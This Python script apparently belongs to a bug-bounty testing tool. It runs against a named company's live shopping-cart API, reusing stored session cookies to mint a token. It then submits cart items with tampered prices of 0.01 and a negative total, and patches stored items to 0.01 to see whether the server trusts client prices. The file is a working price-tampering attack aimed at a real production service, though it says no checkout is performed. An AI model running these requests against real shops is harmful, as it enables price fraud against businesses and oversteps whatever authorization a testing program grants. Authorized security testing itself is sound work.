#!/usr/bin/env python3
"""SAQR session4 battery 8: shopping-cart price-trust battery (b@'s own company).

The client payload includes display_info (client-controlled) and, for
"free form a company" filings, an explicit `total` from the client.
Question: does the server recompute prices from product_id, or trust the
client? Evidence stored, no checkout/payment performed.
"""
import json
import time
from pathlib import Path

import requests

HANDLE = "xxssrf"
BASE = "https://accounts.northwestregisteredagent.com/api/v3/client"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery8-price-trust.json")
H = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI price-trust battery (handle:xxssrf)",
    "Accept": "application/json",
    "Content-Type": "application/json",
    "Origin": "https://accounts.northwestregisteredagent.com",
}
BCO = "9d18b50f-9987-402f-b5f2-1d7c5afe4072"   # b@'s company
PROD = "9fac575a-94fe-49ef-92c3-15b8ebe9fd2f"  # Domestication Out, price 100.0


def api(method, path, bearer, body=None):
    r = requests.request(method, BASE + path,
                         headers={**H, "Authorization": f"Bearer {bearer}"},
                         json=body, timeout=25)
    return {"method": method, "path": path, "status": r.status_code,
            "len": len(r.content), "body": r.text[:800]}


def main():
    import sys
    sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
    import nwra_mint
    res = nwra_mint.mint("b", "secrets/nwra-b-cookies.json")
    if not res.get("ok"):
        raise SystemExit("mint b failed")
    tb = open("/tmp/b-nw-tok.txt").read().strip()

    tests = []
    created = []

    # 1) normal add (server-truth control): real product, no price fields
    rec = api("POST", f"/companies/{BCO}/shopping_basket_items", tb,
              body={"product_id": PROD, "product_type": "filing_products",
                    "quantity": 1, "cart_type_scope": None})
    rec["tag"] = "CTRL-normal-add"
    tests.append(rec)
    created.append(("normal", rec))

    # 2) client-supplied display_info price 0.01
    rec = api("POST", f"/companies/{BCO}/shopping_basket_items", tb,
              body={"product_id": PROD, "product_type": "filing_products",
                    "quantity": 1,
                    "display_info": {"price": "0.01", "product_category": "tamper-probe"},
                    "cart_type_scope": None})
    rec["tag"] = "T1-display-info-price-0.01"
    tests.append(rec)
    created.append(("display", rec))

    # 3) explicit total field (free form a company pattern) with 0.01
    rec = api("POST", f"/companies/{BCO}/shopping_basket_items", tb,
              body={"product_id": PROD, "product_type": "filing_products",
                    "quantity": 1, "total": 0.01, "cart_type_scope": None})
    rec["tag"] = "T2-explicit-total-0.01"
    tests.append(rec)
    created.append(("total", rec))

    # 4) negative total probe (logic abuse)
    rec = api("POST", f"/companies/{BCO}/shopping_basket_items", tb,
              body={"product_id": PROD, "product_type": "filing_products",
                    "quantity": 1, "total": -50.0, "cart_type_scope": None})
    rec["tag"] = "T3-negative-total"
    tests.append(rec)
    created.append(("negative", rec))

    # 5) read back the basket items: what prices got stored?
    rec = api("GET", f"/companies/{BCO}/shopping_basket_items", tb)
    rec["tag"] = "READ-basket-items"
    tests.append(rec)
    rec2 = api("GET", "/shopping_baskets", tb)
    rec2["tag"] = "READ-baskets"
    tests.append(rec2)

    # 6) PATCH the first created item with a modified price (if id returned)
    for tag, rec0 in created:
        try:
            j = json.loads(rec0["body"])
            rid = (j.get("result") or j.get("data") or {}).get("id")
        except Exception:
            rid = None
        if rid:
            rec = api("PATCH", f"/companies/{BCO}/shopping_basket_items/{rid}", tb,
                      body={"price": 0.01})
            rec["tag"] = f"PATCH-item({tag})-price-0.01"
            tests.append(rec)

    out = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
           "handle": HANDLE, "tests": tests}
    OUT.write_text(json.dumps(out, indent=1))
    for t in tests:
        print(f"{t['tag']:34} {t['method']:6} {t['status']} len={t['len']}")


if __name__ == "__main__":
    main()
